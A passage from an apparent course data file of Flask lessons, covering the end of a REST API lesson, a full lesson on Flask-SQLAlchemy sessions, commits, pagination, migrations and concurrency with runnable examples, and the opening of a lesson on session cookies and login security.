  codes: [{ title: 'PYTHON', name: "spec.py", src: `"""How one description can check AND document: a tiny version of what APIFlask or SpecTree do."""
import json
from typing import get_type_hints

class Rule:
    def __init__(self, **limits): self.limits = limits

class ToolIn:
    name: str = Rule(minLength=1, maxLength=80)
    deposit: int = Rule(minimum=0, maximum=200)

NAMES = {str: "string", int: "integer", bool: "boolean"}
TESTS = {"minLength": lambda v, n: len(v) >= n, "maxLength": lambda v, n: len(v) <= n,
         "minimum": lambda v, n: v >= n, "maximum": lambda v, n: v <= n}

def schema(model):                                             # for the document
    hints = get_type_hints(model)
    return {"type": "object", "required": list(hints), "additionalProperties": False,
            "properties": {k: {"type": NAMES[t]} | getattr(model, k).limits for k, t in hints.items()}}

def errors(model, data):                                       # for the check, from the same class
    s = schema(model)
    if not isinstance(data, dict): return ["an object is expected"]
    found = [f"{k}: missing" for k in s["required"] if k not in data] + [f"{k}: unknown" for k in data if k not in s["properties"]]
    for k, rule in s["properties"].items():
        if k not in data: continue
        if NAMES.get(type(data[k])) != rule["type"]: found.append(f"{k}: must be {rule['type']}")
        else: found += [f"{k}: {test} is {rule[test]}" for test in rule.keys() & TESTS.keys() if not TESTS[test](data[k], rule[test])]
    return found

for data in ({"name": "Drill", "deposit": 5}, {"name": "", "deposit": 300}, {"name": "Drill", "deposit": True, "x": 1}, None):
    print(json.dumps(data), "→", sorted(errors(ToolIn, data)) or "fine")
document = {"openapi": "3.1.0", "paths": {"/tools": {"post": {
    "requestBody": {"content": {"application/json": {"schema": schema(ToolIn)}}}, "responses": {"201": {}, "422": {}}}}}}
print(json.dumps(document["paths"]["/tools"]["post"]["requestBody"], indent=1))`, out: `{"name": "Drill", "deposit": 5} → fine
{"name": "", "deposit": 300} → ['deposit: maximum is 200', 'name: minLength is 1']
{"name": "Drill", "deposit": true, "x": 1} → ['deposit: must be integer', 'x: unknown']
null → ['an object is expected']
{
 "content": {
  "application/json": {
   "schema": {
    "type": "object",
    "required": [
     "name",
     "deposit"
    ],
    "additionalProperties": false,
    "properties": {
     "name": {
      "type": "string",
      "minLength": 1,
      "maxLength": 80
     },
     "deposit": {
      "type": "integer",
      "minimum": 0,
      "maximum": 200
     }
    }
   }
  }
 }
}
` }],
  quiz: [["The body is valid JSON, but deposit is minus 5. Which status?",["400 or, more exactly, 422","500","409"],0,"The form is right, the content is not. Choose one of the two and use it everywhere."],["What does Flask answer if the header Content-Type is missing at get_json()?",["It guesses JSON","415","404"],1,"Unsupported Media Type, even if the body looks like JSON."],["Which change needs a new version?",["A new field in the answer","A new address","A renamed field"],2,"Old clients look for the old name."]],
  cheat: ["`return {...}` or `[...]` → JSON; `return data, 201, {\"Location\": …}`; nothing to say: `return \"\", 204`.","`request.get_json()`: wrong header 415, broken text 400; the result may be a list or None.","`ToolIn.model_validate(data)`: all mistakes at once. `extra=\"forbid\"`. PATCH: `model_dump(exclude_unset=True)`.","Never `setattr` for all keys or `Member(**data)`. Put the owner into the query.","`@app.errorhandler(HTTPException)`, `(ValidationError)`, own errors, `(Exception)` → problem details.","Flask writes dates as HTTP dates: send `isoformat()` in UTC. Money: whole cents.","OpenAPI from the same models: APIFlask, flask-smorest, SpecTree. Commit the file.","Adding is free. Removing, renaming, other types: `/api/v2` as a second blueprint over the same core."],
}),
/* == end flask-rest-apis == */
/* == flask-sqlalchemy == */
'flask-sqlalchemy': lesson({
  min: 34,
  learn: ["Give each request a session of its own and always close it","Say what Flask-SQLAlchemy adds to SQLAlchemy, and what it does not","Decide where the commit belongs","Deliver lists in pages, by number or by the last row","Find and stop the 51 queries of a list","Change the tables with Flask-Migrate while the site is running"],
  met: ["Input", "Operation", "Result"],
  boxes: [["req","The request","globe","one visitor, one click"],["ses","The session","layers","objects of this request"],["pool","The pool","server","5 + 10 connections"],["db","The database","db","tools, loans, members"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Four seconds", h: "Why is the list of tools so slow?", 
      p: ["`GET /tools` returns 3,000 tools and takes four seconds. Beside it another mistake has crept in: on Monday mornings the site stands still, and the log says *QueuePool limit of size 5 overflow 10 reached*. And once a visitor saw the change of another one that was never saved. In all three cases the SQL is right. What is wrong is the life around it: when a session begins, when it ends, how much is fetched, and when.",
          "SQLAlchemy itself is explained in the module “SQLAlchemy & Alembic”. Here the subject is the seam between it and Flask. A web application has something that a script does not have: thousands of short requests, several at the same time, each of which can fail in the middle. So there is one rule from which almost everything follows: **one request, one session**. It is opened when needed, used by all the functions of this request, and closed at the end, whatever happens."],
      c: ["key","One request, one session. It is closed at the end, whatever happens."], on: ["db"], o: {"mem":{"l":"Four seconds","c":["16 requests forget to close","the pool has 5 + 10 connections","the 16th waits 30 s, then TimeoutError"],"hl":[2]}},
      f: [["db","mem","good","the pool has 5 + 10 connections"]], note: "sqlalchemy.exc.TimeoutError: QueuePool limit of size 5 overflow 10 reached", m: ["16 requests forget to close","the pool has 5 + 10 connections","the 16th waits 30 s, then TimeoutError"] },
    { tag: "CONCEPT", n: "By hand", h: "How do you tie a session to a request?", 
      p: ["You already know the pattern from the lesson about contexts. `get_session()` looks into `g`: if there is none, it creates one, `g.session = Session()`, and returns it. A function with `@app.teardown_appcontext` takes it out again and closes it. That is all, eight lines. The view, the login check and the service all get the same session and therefore the same objects: `session.get(Member, 5)` twice in one request asks the database only once.",
          "Closing does two things: open changes are rolled back, and the connection goes back to the pool. So an exception in the view needs no special treatment; whatever was not committed is undone. The **engine**, on the other hand, exists once per process. It holds the pool and is created in the factory and never in a view, or else every request opens connections of its own. With gunicorn and `--preload` the engine is created before the fork; then each worker must begin with `engine.dispose(close=False)`."],
      c: ["key","Engine: one per process. Session: one per request, in `g`, closed in `teardown_appcontext`."], on: ["ses"], o: {"mem":{"l":"By hand","c":["login check, view and service ask for member 5","the same session, the same object","1 query"],"hl":[2]}},
      f: [["ses","mem","good","the same session, the same object"]], note: "if \"session\" not in g: g.session = Session()", m: ["login check, view and service ask for member 5","the same session, the same object","1 query"] },
    { tag: "CONCEPT", n: "The extension", h: "What does Flask-SQLAlchemy do for you?", 
      p: ["Exactly this, and a few comforts. `db = SQLAlchemy(model_class=Base)` stands in `extensions.py`, `db.init_app(app)` in the factory, the address in `SQLALCHEMY_DATABASE_URI`. Then `db.session` is a session that belongs to the current app context and is removed at its end. `db.Model` is the base class for the models and invents the name of the table from the class. `db.get_or_404(Tool, 7)` saves two lines, `db.paginate(...)` more.",
          "You write queries as in plain SQLAlchemy 2: `db.session.scalars(db.select(Tool).where(...))`. The old form `Tool.query.filter_by(...)` still works, but is considered *legacy*; in new code avoid it. Three surprises. Outside of a request `db.session` needs an app context. A relative SQLite address lies in the folder `instance`, not in the current one. And the extension has had no new version since September 2023. It still works with SQLAlchemy 2.0, but the eight lines by hand are a real alternative."],
      c: ["key","`db.session` = one session per app context. Queries with `db.select`, not with `Model.query`."], on: ["ses"], o: {"mem":{"l":"The extension","c":["db.get_or_404(Tool, 99)","nothing found","abort(404), the view ends"],"hl":[2]}},
      f: [["ses","mem","good","nothing found"]], note: "tools = db.session.scalars(db.select(Tool).order_by(Tool.name)).all()", m: ["db.get_or_404(Tool, 99)","nothing found","abort(404), the view ends"] },
    { tag: "THEORY", n: "Where is the commit?", h: "Who decides that it is finished?", 
      p: ["Three places are possible. **In every service function**: then “lend a drill and book the deposit” is two transactions, and between them the process can crash: lent, but not booked. **Automatically in the teardown**: that sounds comfortable, but the answer has already been sent when the commit fails, and the visitor reads “saved” although nothing is saved. **In the view**, after the last step and before the answer: one request, one transaction, and a failure becomes an honest error.",
          "So the view, or a small decorator, commits, and the functions below it never do. If they need a new id, `flush()` is enough: it sends the INSERT but ends nothing. After an `IntegrityError` the session is unusable until `rollback()`. Read the error in the view: a unique constraint that is violated becomes a 409. And mails go out only **after** the commit. The other order sends a confirmation for a loan that does not exist."],
      c: ["key","The view commits, once, at the end. Services only `flush`. Mails after the commit."], on: ["ses"], o: {"mem":{"l":"Where is the commit?","c":["lend() and book() commit on their own, crash in between","the drill is lent, the deposit missing","with one commit: both or none"],"hl":[2]}},
      f: [["ses","mem","good","the drill is lent, the deposit missing"]], note: "service.lend(db.session, tool, member); db.session.commit(); send_mail(…)", m: ["lend() and book() commit on their own, crash in between","the drill is lent, the deposit missing","with one commit: both or none"] },
    { tag: "PROBLEM", n: "One per row", h: "Where do 51 queries come from?", 
      p: ["The page shows 50 loans with the names of the members. The view makes one query. Then the template runs `{% for loan in loans %}{{ loan.member.name }}`. Each `loan.member` is an attribute that loads **when it is touched**, so for every row a new query goes out. That is 1 + 50, the *N+1 problem*. With 3,000 tools it is 3,001. On your laptop nobody notices it, because each takes 0.2 ms. In the cloud it takes 1 ms and more, and there are the four seconds.",
          "The remedy stands in the view, not in the template: `select(Loan).options(selectinload(Loan.member))` loads all the members with a second query. For a single object behind each row `joinedload` is fine, one query with a JOIN. So that nobody forgets it, `lazy=\"raise\"` can be set on the relationship: then touching an unloaded attribute is an error, at once and in the test. And a test that counts queries keeps the number low."],
      c: ["warn","An attribute in a template can be a query. Load in the view with `selectinload`, forbid the rest with `lazy=\"raise\"`."], bad: ["db"], o: {"mem":{"l":"One per row","c":["50 loans, loan.member.name in the loop","lazy: 51 queries, selectinload: 2","from 4 s to 30 ms"],"hl":[2]}},
      f: [["db","mem","bad","lazy: 51 queries, selectinload: 2"]], note: "db.select(Loan).options(selectinload(Loan.member))", m: ["50 loans, loan.member.name in the loop","lazy: 51 queries, selectinload: 2","from 4 s to 30 ms"], hub: [["rest","n-plus-one"]] },
    { tag: "CONCEPT", n: "Pages by number", h: "How do you deliver page 2?", 
      p: ["Nobody reads 3,000 tools. With `limit(50).offset(50)` you get the second fifty. This needs a fixed order, `order_by(Tool.name, Tool.id)`; without one the database may order differently each time, and with the name alone two drills of the same name can change places. Then a tool appears twice and another never. For “page 2 of 60” you need a second query, `select(func.count())`, and with large tables this one is often the slower of the two.",
          "`db.paginate(select, per_page=50, max_per_page=100)` does all this: it reads `page` and `per_page` from the address, answers 404 for a page that does not exist, and returns an object with `items`, `total`, `pages`, `has_next` and `iter_pages()` for the template. Without the extension it is ten lines. Never forget the upper limit: `?per_page=1000000` is a request that anybody can send. And the first page is number 1, not 0."],
      c: ["key","Fixed order with the id at the end, an upper limit, and a second query for the total."], on: ["db"], o: {"mem":{"l":"Pages by number","c":["?page=2&per_page=50","LIMIT 50 OFFSET 50","tools 51 to 100, page 2 of 60"],"hl":[2]}},
      f: [["db","mem","good","LIMIT 50 OFFSET 50"]], note: "page = db.paginate(db.select(Tool).order_by(Tool.name, Tool.id), max_per_page=100)", m: ["?page=2&per_page=50","LIMIT 50 OFFSET 50","tools 51 to 100, page 2 of 60"], hub: [["rest","pagination"]] },
    { tag: "THEORY", n: "Pages by the last row", h: "Why is page 2,000 slow?", 
      p: ["`OFFSET 100000` means: read 100,000 rows and throw them away. The later the page, the slower. And there is a second problem: while the phone app loads page after page, somebody adds a tool at the front. Everything moves by one, and the last tool of page 1 comes again as the first of page 2. For lists that people scroll through, and for programs that fetch everything, another way is better: remember the **last row** instead of a number.",
          "`WHERE (name, id) > ('Drill', 7) ORDER BY name, id LIMIT 50` begins exactly behind the drill. With an index on `(name, id)` this is equally fast everywhere, and new rows disturb nothing. The client gets a **cursor**, a text such as `eyJuIjoi…` with the last values, and sends it back. It must not look into it, so you can change what is in it. The price: there is no “page 37” and no total. To know if there is more, fetch 51 rows and show 50."],
      c: ["key","OFFSET reads and throws away. A cursor continues behind the last row, always equally fast."], on: ["db"], o: {"mem":{"l":"Pages by the last row","c":["OFFSET 100000 LIMIT 50","100,050 rows read","the cursor reads 51"],"hl":[2]}},
      f: [["db","mem","good","100,050 rows read"]], note: "where(tuple_(Tool.name, Tool.id) > (last_name, last_id)).limit(51)", m: ["OFFSET 100000 LIMIT 50","100,050 rows read","the cursor reads 51"] },
    { tag: "CONCEPT", n: "Migrations", h: "How does a new column get into the running site?", 
      p: ["`db.create_all()` creates tables that are missing. It never changes one that exists, so after the first week it is useless. **Flask-Migrate** joins Alembic with the `flask` command: `flask db init` once, then `flask db migrate -m \"add colour\"` compares the models with the database and writes a file, and `flask db upgrade` carries it out. Alembic itself is a lesson of its own; what matters here is the order when deploying.",
          "While a new version starts, old and new processes run side by side for a while. So the migration comes **first**, and it has to be bearable for the old code: a new column that may be empty is fine, a renamed one is not. Run `flask db upgrade` as a step of its own before the start, and never inside `create_app()`: with four workers it would run four times at once. Read each generated file, because a renamed column is seen as “delete and add”, and the data are gone."],
      c: ["key","`migrate` writes, you read, `upgrade` carries out: before the start, once, bearable for the old code."], on: ["db"], o: {"mem":{"l":"Migrations","c":["rename name → title","autogenerate writes drop_column + add_column","all the names are gone"],"hl":[2]}},
      f: [["db","mem","good","autogenerate writes drop_column + add_column"]], note: "flask --app tools db upgrade && gunicorn \"tools:create_app()\"", m: ["rename name → title","autogenerate writes drop_column + add_column","all the names are gone"] },
    { tag: "PROBLEM", n: "Monday morning", h: "Why does the pool run dry?", 
      p: ["The pool keeps 5 connections and may open 10 more. A session borrows one at its first query and returns it at the end of the transaction. If a request holds it for long, others have to wait: 30 seconds, then *QueuePool limit … reached*. The usual reasons: a session that is never closed, for example in a thread or a script without teardown; and a slow foreign call **between** query and commit. The view reads the member, calls the payment service for four seconds, and holds a connection all the time.",
          "The cure is seldom a larger pool. Calculate first: 4 workers × 15 connections × 3 servers are 180, and PostgreSQL allows 100 by default. Better: do slow things before the first query or after the commit, and close what you open. Two settings are worth it: `pool_pre_ping=True` checks a connection before use, since the database may have closed it in the night; and `pool_recycle` replaces old ones. In Flask-SQLAlchemy both go into `SQLALCHEMY_ENGINE_OPTIONS`."],
      c: ["warn","A connection is occupied from the first query until commit or close. No slow calls in between."], bad: ["pool"], o: {"mem":{"l":"Monday morning","c":["15 requests wait 4 s for the payment service, each holds a connection","the 16th finds none","the whole site stands still"],"hl":[2]}},
      f: [["pool","mem","bad","the 16th finds none"]], note: "SQLALCHEMY_ENGINE_OPTIONS = {\"pool_pre_ping\": True, \"pool_size\": 5}", m: ["15 requests wait 4 s for the payment service, each holds a connection","the 16th finds none","the whole site stands still"] },
    { tag: "CASE", n: "Tests", h: "How does a test get a database of its own?", 
      p: ["The factory pays off here: `create_app({\"SQLALCHEMY_DATABASE_URI\": \"sqlite://\"})` gives each test an app with an empty database in memory. In memory means: it belongs to **one** connection. If the pool opened a second one, that would see an empty database. So `StaticPool` is needed, one connection for all; Flask-SQLAlchemy sets this by itself. The fixture creates the tables in an app context and yields the client outside of it, or else all requests share one `g`, as you know.",
          "SQLite is quick, but it is not PostgreSQL. It ignores the length of texts, knows no `SELECT … FOR UPDATE`, and checks foreign keys only if you switch that on. So tests of queries and constraints should run against the real database, in a container, with a rollback after each test. For the views the quick one is enough. A good test looks into the database with a **new** session, for the old one shows its own objects, even if the commit was forgotten."],
      c: ["key","A fresh app per test. SQLite in memory needs one connection. Look at the result with a new session."], on: ["ses"], o: {"mem":{"l":"Tests","c":["POST /tools without a commit in the view","answer 201, the same session shows the tool","a new session finds nothing: the test fails, rightly"],"hl":[2]}},
      f: [["ses","mem","good","answer 201, the same session shows the tool"]], note: "create_engine(\"sqlite://\", poolclass=StaticPool)", m: ["POST /tools without a commit in the view","answer 201, the same session shows the tool","a new session finds nothing: the test fails, rightly"] },
    { tag: "TRADE-OFF", n: "Extension or not", h: "Do you still take Flask-SQLAlchemy?", 
      p: ["In favour: every Flask developer knows `db.session`, Flask-Migrate and Flask-Admin expect it, pagination and `get_or_404` are there, and the session is closed for sure. Against it: the models depend on `db` and thus on Flask. A worker, a script or a FastAPI service that wants to use the same models needs an app context for it. And the global `db.session` tempts everybody to write queries anywhere, also in templates and helper functions.",
          "A middle way has proved itself. Define the models with plain `DeclarativeBase` in a package without Flask. Pass the session to the service functions as an argument, `lend(session, tool_id, member_id)`. Where the session comes from is decided by the edge: `db.session` in the view, a `with Session()` in the worker, a session with rollback in the test. Flask-SQLAlchemy 3.1 accepts your own base class through `model_class`, so the change is small. For a new project with one app the extension is still quick to start with."],
      c: ["key","Models without Flask, the session as an argument. Then the extension is only a comfort at the edge."], on: ["ses"], o: {"mem":{"l":"Extension or not","c":["worker wants to use the models","with db.Model it needs create_app()","with DeclarativeBase only an engine"],"hl":[2]}},
      f: [["ses","mem","good","with db.Model it needs create_app()"]], note: "def lend(session, tool_id, member_id): …", m: ["worker wants to use the models","with db.Model it needs create_app()","with DeclarativeBase only an engine"] },
    { tag: "INTERVIEW", n: "Two at once", h: "What if both take the last drill?", 
      p: ["“Your view reads the tool, sees that it is free, and stores the loan. What can go wrong?” Two requests do it at the same time. Both read `free`, both store. The session does not prevent this, for each has its own, and neither sees the other. A check in Python, `if tool.free:`, is always a look into the past. The interviewer wants to hear that the **database** has to decide, and which means it has.",
          "Name three. A **unique constraint**, here on `tool_id` where `returned_at IS NULL`: the second INSERT fails, `IntegrityError`, 409. A **conditional UPDATE**: `UPDATE tool SET lent = true WHERE id = 7 AND lent = false`, and if `rowcount` is 0, somebody was faster. A **lock**: `select(Tool).with_for_update()`, then the second request waits until the first commits. The first is the most reliable, since it also holds for scripts and future colleagues. For long forms take a version column, `version_id_col`: whoever saves an old version gets a 409."],
      c: ["key","Checking in Python is a look into the past. Constraint, conditional UPDATE or lock: the database decides."], on: ["db"], o: {"mem":{"l":"Two at once","c":["two POSTs for drill 7 at the same time","UPDATE … WHERE lent = false","rowcount 1 and 0: 204 and 409"],"hl":[2]}},
      f: [["db","mem","good","UPDATE … WHERE lent = false"]], note: "Index(\"one_open_loan\", Loan.tool_id, unique=True, postgresql_where=Loan.returned_at.is_(None))", m: ["two POSTs for drill 7 at the same time","UPDATE … WHERE lent = false","rowcount 1 and 0: 204 and 409"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["One engine per process, one session per request, closed in the teardown. The view commits once at the end, services only flush, and mails go out afterwards. What a template needs is loaded in the view. Lists have a fixed order, an upper limit, and pages by number or by cursor. Migrations run before the start and leave the old code alive. No slow calls while a connection is held. And when two want the same thing, a constraint decides.",
          "The list of tools now takes 30 milliseconds: 2 queries, 50 rows, a cursor for the phone app. On Monday morning nobody waits any more, since the call to the payment service has moved behind the commit. A new session in each test has found two forgotten commits. Now the admin wants to know *who* lent the drill, and members want to see their own loans only. For this the site has to recognise people again, from one request to the next. That is the next lesson."],
      c: ["key","One session per request, one commit per request, pages instead of everything."], on: ["req"], o: {"mem":{"l":"The rules","c":["3,000 tools, 4 s","50 rows, 2 queries, cursor","30 ms"],"hl":[2]}},
      f: [["req","mem","good","50 rows, 2 queries, cursor"]], note: "open → load → change → commit → answer → close", m: ["3,000 tools, 4 s","50 rows, 2 queries, cursor","30 ms"] },
  ],
  code: { title: 'PYTHON', name: "per_request.py", lib: "Flask 3.1 + SQLAlchemy 2", src: `from flask import Flask, abort, g, request
from sqlalchemy import ForeignKey, create_engine, event, select, update
from sqlalchemy.exc import IntegrityError
from sqlalchemy.orm import DeclarativeBase, Mapped, Session, mapped_column, relationship, selectinload
from sqlalchemy.pool import StaticPool

class Base(DeclarativeBase): pass                       # plain models, no Flask in them
class Member(Base):
    __tablename__ = "member"
    id: Mapped[int] = mapped_column(primary_key=True)
    name: Mapped[str]
class Tool(Base):
    __tablename__ = "tool"
    id: Mapped[int] = mapped_column(primary_key=True)
    name: Mapped[str] = mapped_column(unique=True)
    lent: Mapped[bool] = mapped_column(default=False)
class Loan(Base):
    __tablename__ = "loan"
    id: Mapped[int] = mapped_column(primary_key=True)
    tool_id: Mapped[int] = mapped_column(ForeignKey("tool.id"))
    member_id: Mapped[int] = mapped_column(ForeignKey("member.id"))
    member: Mapped[Member] = relationship()

def lend(session, tool_id, member_id):                  # the service: no Flask, no commit
    taken = session.execute(update(Tool).where(Tool.id == tool_id, Tool.lent.is_(False)).values(lent=True)).rowcount
    if not taken: return None                           # somebody was faster, and the database has decided
    session.add(loan := Loan(tool_id=tool_id, member_id=member_id))
    session.flush()                                     # gives the id, ends nothing
    return loan

def create_app():
    app = Flask("tools")
    app.engine = create_engine("sqlite://", poolclass=StaticPool)        # one per process
    Base.metadata.create_all(app.engine)
    app.logger.disabled = True

    def db():                                           # one per request
        if "session" not in g: g.session = Session(app.engine)
        return g.session
    @app.teardown_appcontext
    def close(error):
        if (session := g.pop("session", None)) is not None: session.close()

    @app.post("/tools")
    def add():
        db().add(tool := Tool(name=request.json["name"]))
        try: db().commit()
        except IntegrityError: db().rollback(); abort(409)
        return {"id": tool.id}, 201
    @app.post("/tools/forgotten")
    def forgotten():
        db().add(tool := Tool(name="Ghost")); db().flush()
        return {"id": tool.id}, 201                     # no commit: close() rolls back
    @app.post("/tools/<int:id>/loans")
    def borrow(id):
        loan = lend(db(), id, member_id=request.json["member"]) or abort(409)
        db().commit()
        return {"loan": loan.id}, 201
    @app.get("/loans")
    def loans():
        query = select(Loan).order_by(Loan.id)
        if request.args.get("eager"): query = query.options(selectinload(Loan.member))
        return [loan.member.name for loan in db().scalars(query)]
    return app

app = create_app()
with Session(app.engine) as s:
    s.add_all([Member(name=f"member {n}") for n in range(1, 21)] + [Tool(name=f"tool {n}") for n in range(1, 21)]); s.commit()

client = app.test_client()
print("new:", client.post("/tools", json={"name": "Drill"}).status_code, " same name:", client.post("/tools", json={"name": "Drill"}).status_code)
print("forgotten commit:", client.post("/tools/forgotten").status_code, end=" ")
with Session(app.engine) as s: print("→ in the database:", s.scalar(select(Tool).where(Tool.name == "Ghost")))
print("the last drill:", [client.post("/tools/21/loans", json={"member": m}).status_code for m in (1, 2)])
for n in range(1, 21): client.post(f"/tools/{n}/loans", json={"member": n})

queries = []
event.listen(app.engine, "before_cursor_execute", lambda c, cur, sql, *more: queries.append(sql))
for path in ("/loans", "/loans?eager=1"):
    queries.clear(); rows = client.get(path).json
    print(f"{path:15} {len(rows)} rows, {len(queries)} queries")`, out: `new: 201  same name: 409
forgotten commit: 201 → in the database: None
the last drill: [201, 409]
/loans          21 rows, 21 queries
/loans?eager=1  21 rows, 2 queries
` },
  codes: [{ title: 'PYTHON', name: "pages.py", src: `"""Pages by number and by cursor, with sqlite3 and without any package."""
import base64, json, sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE tool (id INTEGER PRIMARY KEY, name TEXT)")
names = ["Axe", "Drill", "Drill", "Hammer", "Ladder", "Saw", "Tape"]
db.executemany("INSERT INTO tool (name) VALUES (?)", [(n,) for n in names])
db.execute("CREATE INDEX tool_name ON tool (name, id)")

def by_number(page, per_page=3, most=100):
    per_page = max(1, min(per_page, most))
    total = db.execute("SELECT count(*) FROM tool").fetchone()[0]
    rows = db.execute("SELECT id, name FROM tool ORDER BY name, id LIMIT ? OFFSET ?", (per_page, (page - 1) * per_page)).fetchall()
    return {"items": rows, "page": page, "pages": -(-total // per_page), "total": total}

def encode(row): return base64.urlsafe_b64encode(json.dumps([row[1], row[0]]).encode()).decode()
def decode(cursor): return json.loads(base64.urlsafe_b64decode(cursor))

def by_cursor(cursor=None, limit=3):
    where, values = ("WHERE (name, id) > (?, ?)", decode(cursor)) if cursor else ("", [])
    rows = db.execute(f"SELECT id, name FROM tool {where} ORDER BY name, id LIMIT ?", (*values, limit + 1)).fetchall()
    return {"items": rows[:limit], "next": encode(rows[limit - 1]) if len(rows) > limit else None}      # one more row tells if there is more

def show(rows): return ", ".join(f"{name}#{id}" for id, name in rows)

print("page 1:  ", show(by_number(1)["items"]), "| pages:", by_number(1)["pages"])
first = by_cursor()
print("cursor 1:", show(first["items"]))
db.execute("INSERT INTO tool (name) VALUES ('Anvil')")                  # somebody adds a tool in between
print("… an anvil is added at the front …")
print("page 2:  ", show(by_number(2)["items"]), "  ← Drill#3 once more")
second = by_cursor(first["next"])
print("cursor 2:", show(second["items"]))
print("cursor 3:", show(by_cursor(second["next"])["items"]), "| more:", by_cursor(second["next"])["next"])
for text, sql in (("offset", "SELECT id FROM tool ORDER BY name, id LIMIT 3 OFFSET 3"),
                  ("cursor", "SELECT id FROM tool WHERE (name, id) > ('Drill', 3) ORDER BY name, id LIMIT 3")):
    print(f"{text}: {db.execute('EXPLAIN QUERY PLAN ' + sql).fetchone()[3]}")`, out: `page 1:   Axe#1, Drill#2, Drill#3 | pages: 3
cursor 1: Axe#1, Drill#2, Drill#3
… an anvil is added at the front …
page 2:   Drill#3, Hammer#4, Ladder#5   ← Drill#3 once more
cursor 2: Hammer#4, Ladder#5, Saw#6
cursor 3: Tape#7 | more: None
offset: SCAN tool USING COVERING INDEX tool_name
cursor: SEARCH tool USING COVERING INDEX tool_name (name>?)
` }, { title: 'PYTHON', name: "with_extension.py", norun: true, src: `# extensions.py: Flask-SQLAlchemy 3.1 and Flask-Migrate 4.1 (not run here)
from flask_migrate import Migrate
from flask_sqlalchemy import SQLAlchemy
from sqlalchemy.orm import DeclarativeBase

class Base(DeclarativeBase): pass
db, migrate = SQLAlchemy(model_class=Base), Migrate()

# __init__.py
def create_app(config=None):
    app = Flask(__name__)
    app.config.from_mapping(SQLALCHEMY_DATABASE_URI="postgresql+psycopg://…",
                            SQLALCHEMY_ENGINE_OPTIONS={"pool_pre_ping": True, "pool_size": 5})
    app.config.update(config or {})
    db.init_app(app); migrate.init_app(app, db)
    …

# tools/routes.py
@bp.get("/")
def index():                                        # reads ?page= and ?per_page= itself
    page = db.paginate(db.select(Tool).order_by(Tool.name, Tool.id), max_per_page=100)
    return render_template("tools/index.html", page=page)

@bp.post("/<int:id>/loans")
@login_required
def borrow(id):
    tool = db.get_or_404(Tool, id)
    service.lend(db.session, tool.id, current_user.id)
    db.session.commit()                             # one commit, here
    mail.loan_confirmed.delay(tool.id)              # after it
    return redirect(url_for(".show", id=id), 303)

# conftest.py
@pytest.fixture
def app():
    app = create_app({"TESTING": True, "SQLALCHEMY_DATABASE_URI": "sqlite://"})
    with app.app_context(): db.create_all()         # the context ends before the test begins
    return app

# shell
# flask --app tools db migrate -m "add colour"      writes migrations/versions/….py: read it!
# flask --app tools db upgrade                      before the new version starts` }],
  quiz: [["Where does the commit belong?",["Into every service function","Into the view, once, before the answer","Into the teardown"],1,"In the teardown the answer has already gone out, and in the services one action becomes several transactions."],["50 loans are shown with the name of the member, and 51 queries run. What helps?",["A larger pool","selectinload(Loan.member) in the view","A cache in g"],1,"Then the members come with one second query."],["What is the advantage of a cursor over OFFSET?",["It knows the total number","You can jump to page 37","It is equally fast everywhere, and new rows move nothing"],2,"It continues behind the last row that was seen."]],
  cheat: ["Engine once per process (factory). Session per request: `g`, closed in `teardown_appcontext`.","Flask-SQLAlchemy: `db.session.scalars(db.select(Tool))`, `db.get_or_404`, `db.paginate`. `Model.query` is legacy.","The view commits once, before the answer. Services: `flush()`. Mails after the commit.","N+1: `selectinload(Loan.member)` in the view, `lazy=\"raise\"` on the relationship, count queries in tests.","Pages: `ORDER BY name, id`, `LIMIT/OFFSET`, upper limit. Long lists: `WHERE (name, id) > (…)`, fetch one more.","Migrations: `flask db migrate`, read it, `flask db upgrade` before the start, never in `create_app()`.","Pool: no slow calls between query and commit; `pool_pre_ping=True`.","Two at once: unique constraint, `UPDATE … WHERE lent = false` + `rowcount`, or `with_for_update()`."],
}),
/* == end flask-sqlalchemy == */
/* == flask-auth == */
'flask-auth': lesson({
  min: 33,
  learn: ["Say what is really in the session cookie, and who can read it","Avoid the traps of the session: nested changes, size, logout","Build login and `login_required`, with Flask-Login or by hand","Set the cookie and the secret key correctly, and change the key","Decide between a session and a token","Protect the login itself against guessing and foreign redirects"],
  met: ["Input", "Operation", "Result"],
  boxes: [["who","The member","user","Mia, on her phone"],["cook","The cookie","lock","signed, not encrypted"],["login","The login","shield","who are you?"],["tok","The token","globe","for the phone app"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Forgotten", h: "Why does the site not know Mia any more after one click?", 
      p: ["HTTP has no memory. Mia types her password, the server says “hello Mia”, and with the next click she is a stranger again. So the browser has to bring something along each time, and the server has to believe it. The first volunteer solved this with a cookie `user=5`. That worked until Ben opened the developer tools and turned the 5 into a 1. Number 1 is the administrator.",
          "So the thing that is brought along must not be **forgeable**. There are two ways. The server signs what stands in the cookie, then nobody can change it: that is Flask’s session. Or the cookie contains only a long random number, and the server looks up who it belongs to. This lesson shows what Flask gives you, how a login is built on it, and what the phone app gets instead of a cookie. How passwords are stored and how a JWT works inside are lessons in the module “Authentication & Web Security”."],
      c: ["key","HTTP forgets. The browser brings a proof along, and the proof must not be forgeable."], on: ["who"], o: {"mem":{"l":"Forgotten","c":["cookie user=5 is changed to user=1","the server believes it","Ben is the administrator"],"hl":[2]}},
      f: [["who","mem","good","the server believes it"]], note: "Set-Cookie: user=5   # never like this", m: ["cookie user=5 is changed to user=1","the server believes it","Ben is the administrator"] },
    { tag: "CONCEPT", n: "The session", h: "What is really in Flask’s cookie?", 
      p: ["`session` looks like a dict: `session[\"user\"] = 5`. At the end of the request Flask writes the **whole content** as JSON into the cookie, in base64, with a time and a signature behind it: `eyJ1c2VyIjo1fQ.ay9x….Eb5p…`. On the server nothing is stored. At the next request the signature is checked with the `SECRET_KEY`. If it fits, the content becomes the dict again; if not, you get an empty session, without an error message.",
          "Signed does **not** mean encrypted. Everybody can decode the first part, Mia herself and whoever sits at her computer: `{\"user\":5}`. So nothing belongs in there that she must not see: no internal note, no price limit, no solution of a captcha. And a browser stores about 4 KB per cookie; what is larger is thrown away, and Flask only warns in the log. Keep small things in it: the number of the user, the language, the CSRF token, a flash message."],
